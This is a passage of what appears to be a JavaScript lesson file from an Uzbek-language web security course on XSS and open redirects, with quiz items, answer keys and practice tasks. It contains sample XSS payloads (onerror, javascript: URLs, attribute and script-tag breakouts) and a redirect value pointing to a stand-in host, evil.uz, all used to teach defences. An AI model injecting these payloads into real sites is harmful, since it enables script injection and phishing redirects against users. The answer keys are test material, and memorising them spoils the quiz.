      ['Open redirect (ochiq yo\'naltirish)', "sayt foydalanuvchini parametrda berilgan istalgan tashqi manzilga yuborishi."],
      ['Defense in depth (ko\'p qatlamli himoya)', "bitta himoya yorilsa ham keyingisi ushlab qoladigan bir necha qatlam."],
    ],
    life: [['🧪', 'Shisha idish', "Laborant noma'lum suyuqlikni qo'li bilan emas, maxsus idishda tashiydi — u to'kilsa ham hech narsaga tegmaydi. Foydalanuvchi matni ham doim \"idishda\" (textContent, kodlash) yursin."]],
    practice: [{ title: 'escapeHtml', text: "O'zingiz escapeHtml yozing va `<img src=x onerror=alert(1)>` ni innerHTML ga u orqali qo'yib, matn bo'lib ko'rinishini tekshiring." }, { title: 'DOMPurify', text: "`npm i dompurify` qiling va `<b>ok</b><img src=x onerror=alert(1)>` ni tozalab, natijani konsolda ko'ring." }],
    items: [
      ch("escapeHtml da `&` ni nega birinchi almashtirish kerak?", "Aks holda `&lt;` qayta buziladi", ["& HTML dagi eng ko'p uchraydigan belgi", "Brauzer & ni o'qimaydi", "Tartib umuman ahamiyatsiz"], "`<` avval `&lt;` ga aylansa, keyingi `&` almashtiruvi uni `&amp;lt;` ga aylantirib, ekranda `&lt;` matni ko'rinadi."),
      ch("React da qaysi kod XSS ga ochiq?", "<a href={user.site}>Sayt</a>", ["<p>{user.bio}</p>", "<input value={user.name} readOnly />", "<img alt={user.name} />"], "React matnni escape qiladi, lekin `javascript:` URL ni bloklamaydi — scheme ni o'zingiz tekshirasiz."),
      ch("Foydalanuvchi bio sida qalin va kursiv matn yoza olishi kerak. To'g'ri yechim?", "DOMPurify bilan allowlist tozalash", ["innerHTML ga to'g'ridan-to'g'ri qo'yish", "<script> so'zini replace qilish", "Matnni base64 qilib saqlash"], "HTML kerak bo'lganda ishonchli sanitizer va minimal ruxsat ro'yxati ishlatiladi."),
      ch("Quyidagi tekshiruv qaysi qiymatni o'tkazib yuboradi?", "' javascript:alert(1)'", ["javascript:alert(1)", "https://site.uz/profile/ali", "mailto:a@b.uz"], "Bosh dagi bo'sh joy startsWith ni aldaydi, brauzer esa uni baribir javascript: deb tushunadi. `new URL()` bilan protocol ni tekshiring.", "function safe(href) {\n  return !href.startsWith('javascript:');\n}"),
      ch("Atribut ichiga qiymat qo'yildi: `'<input value=\"' + v + '\">'`. Qaysi belgi kodlanmasa XSS bo'ladi?", '" (qo\'shtirnoq)', ["< (kichik)", "/ (slash)", "= (tenglik belgisi)"], "Qo'shtirnoq atributni yopadi va hujumchi `\" onfocus=alert(1) autofocus=\"` qo'sha oladi."),
      ch("Kodlashni qachon bajarish to'g'ri?", "HTML ga chiqarishdan oldin", ["Bazaga yozishdan oldin", "Faqat server tomonda bir marta", "Foydalanuvchi kiritayotganda"], "Kontekst chiqishda ma'lum bo'ladi; bazada asl matn saqlanadi."),
      ch("Login dan keyin `?next=` ga yo'naltirish bor. Qaysi qiymat bloklanishi kerak?", "//evil.uz/login", ["/orders", "/profile?tab=orders", "/cart#top"], "`//evil.uz` — protocol-relative URL, u boshqa domenga olib ketadi. Faqat `/` bilan boshlanib, `//` yoki `/\\` bilan boshlanmaydigan yo'llarga ruxsat."),
      ch("Trusted Types nima beradi?", "innerHTML ga oddiy satrni taqiqlaydi", ["Barcha skriptlarni shifrlaydi", "Cookie larni HttpOnly qiladi", "CORS sarlavhalarini serverda avtomatik sozlaydi"], "Yoqilganda sink lar faqat policy dan o'tgan TrustedHTML qiymatini qabul qiladi, shuning uchun xavfli joylar bir joyga yig'iladi."),
      ch("`<script>` ichiga `JSON.stringify(data)` qo'yildi. Qaysi qiymat sahifani buzadi?", "\"</script><script>alert(1)\"", ["\"salom dunyo, bugun havo yaxshi\"", "\"a & b\"", "\"5 > 3\""], "JSON.stringify `</script>` ni o'zgartirmaydi va HTML parser script tegni o'sha joyda yopadi. `<` ni `\\u003c` ga almashtirish kerak."),
      fill("HTML da `<` belgisining kodlangan ko'rinishi: `&__;`", 'lt', "`&lt;` — less than, `&gt;` — greater than.", ['LT']),
      fill("React da HTML satrni to'g'ridan-to'g'ri qo'yadigan prop: `____SetInnerHTML`", 'dangerously', "Nomi ataylab qo'rqinchli: bu prop ga faqat tozalangan HTML berilsin."),
      order("Foydalanuvchi HTML ini xavfsiz ko'rsatish tartibi", ["HTML ni API dan olish", "DOMPurify bilan tozalash", "dangerouslySetInnerHTML ga berish", "CSP qo'shimcha himoya sifatida"], "Tozalash render dan oldin, CSP esa sanitizer yorilib qolsa ushlab qoluvchi oxirgi qatlam."),
    ],
  });
};
